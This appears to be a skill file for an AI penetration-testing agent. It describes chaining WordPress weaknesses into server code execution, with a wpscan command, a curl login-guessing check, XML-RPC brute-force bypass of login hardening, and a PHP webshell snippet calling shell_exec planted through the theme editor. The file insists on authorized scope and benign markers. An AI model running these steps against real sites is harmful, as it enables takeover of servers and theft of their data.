---
name: wordpress-full-compromise
description: 'Chains WordPress weaknesses into full server compromise (code execution) — the
  end-to-end attack from a foothold to a webshell. Covers weak-credential / brute-force login to
  admin (wp-login.php and the XML-RPC system.multicall amplifier), the authenticated admin
  plugin/theme editor → PHP webshell path, vulnerable-plugin/theme RCE (known CVEs and arbitrary
  file upload), unrestricted media/upload → executable shell, and privilege escalation from a
  low-priv account. Use when a WordPress target is in scope and the goal is to demonstrate code
  execution by chaining recon findings into admin access and then RCE. Activates for wp-admin,
  plugin/theme editor, wp-content/uploads, vulnerable plugin CVEs, arbitrary file upload, and
  XML-RPC brute to admin.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- wordpress
- attack-chain
- rce
- webshell
- plugin-theme-editor
- file-upload
- privilege-escalation
- credential-brute-force
- bug-bounty
- ATT&CK-T1190
- ATT&CK-T1505.003
- OWASP-A06
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
- T1505.003
owasp:
- A06:2021-Vulnerable-and-Outdated-Components
related_skills:
- hunt-rce
- hunt-auth-bypass
- hunt-file-upload
- wp-mass-recon
- xmlrpc-exploitation
---
# WordPress Full Compromise (Attack Chain)

## When to Use

Use this skill when a WordPress target is in scope and the objective is to **demonstrate code
execution** by stitching individual findings — a weak admin password, a vulnerable plugin, an open
upload — into a complete chain that ends in a webshell. WordPress powers a huge share of the web and
its compromise pattern is well-trodden: get to `wp-admin` as an administrator, then turn admin access
into PHP execution via the built-in editor, a vulnerable component, or an upload primitive.

This is a **chain skill** — it sequences the other WordPress skills into a single narrative. Priority
entry points (any one can start the chain):

- Weak/guessable admin credentials, or a brute-forceable login (via XML-RPC `system.multicall`)
- A vulnerable plugin/theme with a known RCE or arbitrary-file-upload CVE
- An unrestricted media/upload feature that serves uploaded PHP
- A low-privilege account plus a privilege-escalation flaw to reach admin

**Authorization:** only run this against a target inside the written engagement scope, and treat the
whole chain as live exploitation. **Achieve code execution with a benign marker only** (echo a unique
string / return `id`), never deploy a real backdoor, never pivot beyond the proof, and remove any
artifact you upload. Get explicit authorization before the brute-force and RCE steps — these are
intrusive and modify the target.

## Prerequisites

- `wp-mass-recon` output (WordPress version, plugin/theme inventory, exposed `xmlrpc.php`, user list).
- `curl`, `python3`, and `wpscan` (with a configured API token for the vulnerability database).
- A password list for authorized brute-force testing; the `xmlrpc-exploitation` skill for amplification.
- An out-of-band listener for blind RCE confirmation and a benign PHP marker shell for PoC.
- A throwaway test account where registration is open, to exercise privilege-escalation paths.

## The Execution Proof (read first — non-negotiable)

**Reaching `wp-admin` is a milestone, not the finding. Demonstrated code execution is.** This is the
grounding discipline: the chain is only "full compromise" when you prove arbitrary PHP/command
execution on the server — with a benign marker — and you can document every hop that got you there.

**NOT the finding:** an admin login alone; a plugin that is *version-vulnerable* but not proven
exploitable here; an upload that stores a `.php` you cannot execute. **IS the finding:** a webshell or
editor-planted PHP returning `id`/`whoami` or hitting your OOB listener, with the full path —
foothold → admin → RCE — reproducible and evidenced. Stop at the proof; do not persist or pivot.

## Workflow

### Step 1 — Inventory from recon (know the attack surface)
From `wp-mass-recon`/`wpscan`, record the WordPress core version, every plugin/theme and its version,
whether `xmlrpc.php` is open, the enumerated usernames, and whether registration is open:
```bash
wpscan --url "https://$TARGET" --enumerate u,vp,vt --api-token "$WPSCAN_TOKEN" --format cli
```
This drives which branch of the chain is viable.

### Step 2 — Branch A: gain admin via credentials / brute force
Test weak/default credentials on `wp-login.php`; if it is rate-limited or MFA-gated, pivot to the
XML-RPC `system.multicall` amplifier (see `xmlrpc-exploitation`), which bypasses the login hardening:
```bash
# wp-login direct check (authorized, low rate)
curl -sk -c cookies.txt "https://$TARGET/wp-login.php" -d "log=admin&pwd=PASSWORD&wp-submit=Log+In" \
  -o /dev/null -w "%{http_code}\n"
# A 302 to /wp-admin/ with auth cookies set = success. Otherwise use XML-RPC multicall brute.
```
A real auth success (admin dashboard reachable with the session) advances the chain to Step 5.

### Step 3 — Branch B: vulnerable plugin/theme RCE
If recon flagged a component with a known RCE or arbitrary-upload CVE, exploit that directly (often
no admin needed). Validate the version is actually the vulnerable one and the code path is reachable
before claiming it — a version match is a lead, not proof:
```bash
# example shape: confirm the vulnerable endpoint exists, then exercise the documented PoC for that CVE
curl -sk -o /dev/null -w "%{http_code}\n" "https://$TARGET/wp-content/plugins/VULN-PLUGIN/VULN-ENDPOINT.php"
```
Confirm with the CVE's own proof (benign command output / OOB callback), then jump to Step 6.

### Step 4 — Branch C: unrestricted upload → executable shell
If a media/upload or import feature accepts a PHP (or double-extension / polyglot) file and serves it
from a web-readable path, that is a direct RCE primitive (hand the bypass depth to `hunt-file-upload`):
```bash
# after obtaining an upload, confirm execution from the served path
curl -sk "https://$TARGET/wp-content/uploads/$(date +%Y/%m)/marker.php?cmd=id"
```

### Step 5 — Admin → webshell via the plugin/theme editor
With administrator access, the built-in **Appearance → Theme File Editor** (or Plugin Editor) writes
PHP that executes on next request — the classic admin-to-RCE step. Append a benign marker handler to
a theme file (e.g. `404.php`) rather than defacing a live one:
```php
// benign PoC appended to an inactive theme template — returns a marker, not a persistent backdoor
<?php if (($_GET['hbmarker'] ?? '') === 'UNIQUE123') { echo 'HANNIBAL-RCE-'.shell_exec('id'); } ?>
```
```bash
curl -sk "https://$TARGET/wp-content/themes/THEME/404.php?hbmarker=UNIQUE123"   # expect: id output
```
Note: if the editor is disabled (`DISALLOW_FILE_EDIT`), fall back to uploading a malicious plugin ZIP
via **Plugins → Add New → Upload**, which is the same admin-to-RCE capability.

### Step 6 — Confirm execution, document the full chain, clean up
Confirm the marker fires (command output or OOB hit), screenshot each hop, and write the chain as a
single narrative: foothold (which branch) → admin/RCE primitive → code execution. Then **remove the
uploaded shell / editor change**. Do not install persistence or pivot to other hosts.

## Chain & Branch Reference

| Entry | Path to admin/RCE | Hand-off skill |
|-------|-------------------|----------------|
| Weak/guessable admin password | `wp-login.php` login | this skill (Step 2) |
| Hardened login (rate limit/MFA) | XML-RPC `system.multicall` brute → admin | `xmlrpc-exploitation` |
| Vulnerable plugin/theme | known CVE RCE / arbitrary upload | `hunt-rce` |
| Open upload/media/import | PHP/polyglot upload → served shell | `hunt-file-upload` |
| Low-priv account | privilege-escalation flaw → admin | `hunt-auth-bypass` |
| Admin obtained (any branch) | Theme/Plugin editor or malicious plugin ZIP → PHP | this skill (Step 5) |

Admin-to-RCE options once you hold an administrator session: Theme File Editor, Plugin Editor, upload
a crafted plugin ZIP, or (with DB access) inject PHP via an option/widget that is later `eval`'d.

## Validation Gate (before reporting)

Confirm all three — this is the grounding gate that separates a finding from "I logged into wp-admin":

1. **What can the attacker do now?** Proven code execution: a webshell/editor marker returning
   `id`/`whoami` or an OOB callback. Admin access alone, or a version-vulnerable plugin not exercised
   here, is not full compromise.
2. **What does the victim lose?** Full server-side code execution → site takeover, data theft,
   defacement, malware/SEO-spam injection, and a pivot into the hosting environment — state the blast radius.
3. **Reproducible in 10 minutes from scratch?** Every hop reproduces (the foothold still works, the
   RCE primitive still fires), the chain is documented end-to-end, and a second tester can follow it.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Attack chain** | Sequencing individual weaknesses (cred → admin → RCE) into one end-to-end compromise |
| **Plugin/theme editor** | Built-in admin feature that writes server-side PHP — the canonical admin→RCE step |
| **Malicious plugin ZIP** | Uploading a crafted plugin when the file editor is disabled — same RCE capability |
| **DISALLOW_FILE_EDIT** | `wp-config.php` flag that disables the editors; pushes you to the plugin-upload path |
| **Polyglot/double-extension** | Upload-filter bypass producing a file that the server executes as PHP |

## Tools & Systems

- **wpscan** — version/plugin/theme/user enumeration and vulnerability-database lookups
- **curl + python3** — login/brute checks, CVE PoC delivery, and webshell confirmation
- **xmlrpc-exploitation skill** — the `system.multicall` amplifier when the login is hardened
- **Burp Collaborator / interactsh** — blind-RCE confirmation for the marker shell

## Common Pitfalls

- **Stopping at admin login.** Full compromise requires demonstrated code execution — finish the chain.
- **Claiming RCE from a version match.** Confirm the vulnerable code path is reachable and fires here.
- **Uploading a `.php` you can't execute.** A stored shell in a non-served path is not RCE — confirm execution.
- **Defacing a live theme file.** Append a benign marker to an inactive template; don't break the site.
- **Leaving the shell behind.** Remove every artifact after proving execution.
- **Ignoring `DISALLOW_FILE_EDIT`.** When the editor is off, use the malicious-plugin-ZIP upload path.

## Related Skills & Chains

- **xmlrpc-exploitation** — the `system.multicall` brute amplifier that gets you to admin when
  `wp-login.php` is rate-limited or MFA-gated (Branch B of this chain).
- **hunt-rce** — deep exploitation of the vulnerable-plugin/theme CVE branch once a component is flagged.
- **hunt-file-upload** — upload-filter bypass techniques for the open-upload-to-shell branch.
- **hunt-auth-bypass** — privilege-escalation and auth-bypass paths to reach an administrator account.
- **wp-mass-recon** — the upstream inventory (version, plugins, users, xmlrpc) that selects which branch is viable.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public bug-bounty
disclosures; see the source repo for the full report citations.*
